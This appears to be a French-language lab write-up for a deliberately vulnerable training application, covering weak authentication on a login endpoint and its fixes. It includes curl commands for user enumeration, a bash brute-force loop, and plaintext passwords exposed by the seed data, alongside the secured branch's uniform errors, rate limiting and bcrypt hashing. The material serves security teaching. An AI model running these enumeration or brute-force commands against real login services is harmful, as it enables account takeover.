# VULN-06 — Authentification faible

**Endpoint :** `POST /api/auth/login`
**Fichier vulnérable :** `backend/src/routes/auth.ts`, `backend/prisma/seed.ts`

## A. User enumeration

### Requête (email existant, mauvais password)

```bash
curl -i -X POST http://localhost:4000/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@test.local","password":"WRONG"}'
```

### Réponse vulnérable

```http
HTTP/1.1 401 Unauthorized

{ "message": "Incorrect password" }
```

### Requête (email inexistant)

```bash
curl -i -X POST http://localhost:4000/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"ghost@x.com","password":"WRONG"}'
```

### Réponse vulnérable

```http
HTTP/1.1 401 Unauthorized

{ "message": "Email not found" }
```

→ Différence claire entre les deux messages → l'attaquant peut énumérer la liste des emails valides.

## B. Brute force (pas de rate limit)

```bash
for i in $(seq 1 200); do
  curl -s -o /dev/null -w "%{http_code}\n" \
    -X POST http://localhost:4000/api/auth/login \
    -H 'Content-Type: application/json' \
    -d '{"email":"admin@test.local","password":"x'$i'"}'
done | sort -u
# → 401 (toutes les tentatives passent, aucun 429)
```

## C. Mots de passe stockés en clair

Couplage avec VULN-02 ou VULN-03 — le listing des users / l'exfiltration via SQLi révèle les passwords en clair :

```json
{ "email": "admin@test.local", "passwordHash": "Admin123!" }
```

→ `passwordHash` contient le mot de passe en clair (le seed `vulnerable` stocke `password` directement, pas un hash).

## Réponse sécurisée (branche `secure`)

### User enumeration corrigée

```bash
curl -i -X POST http://localhost:4000/api/auth/login \
  -d '{"email":"admin@test.local","password":"WRONG"}' \
  -H 'Content-Type: application/json'
# → 401 { "message": "Invalid credentials" }

curl -i -X POST http://localhost:4000/api/auth/login \
  -d '{"email":"ghost@x.com","password":"WRONG"}' \
  -H 'Content-Type: application/json'
# → 401 { "message": "Invalid credentials" }
```

→ Message **identique** dans les deux cas.

### Rate limiting

```bash
for i in $(seq 1 15); do
  curl -s -o /dev/null -w "%{http_code}\n" \
    -X POST http://localhost:4000/api/auth/login \
    -H 'Content-Type: application/json' \
    -d '{"email":"admin@test.local","password":"x'$i'"}'
done
# → 401, 401, ..., 401 (10 fois), puis 429, 429, ...
```

### Passwords hashés

```bash
# Sur la branche secure, le seed appelle bcrypt.hash(password, 10).
# Une fuite de la table User retourne :
# "passwordHash": "$2a$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy"
```

Brute force hors-ligne d'un hash bcrypt cost 10 : ~200ms / essai → 8.6M essais/jour, vs millions/seconde sur du sha1 ou md5.

## Capture (optionnel)

> `screenshots/vuln-06-user-enum.png`, `screenshots/vuln-06-bruteforce.png`.
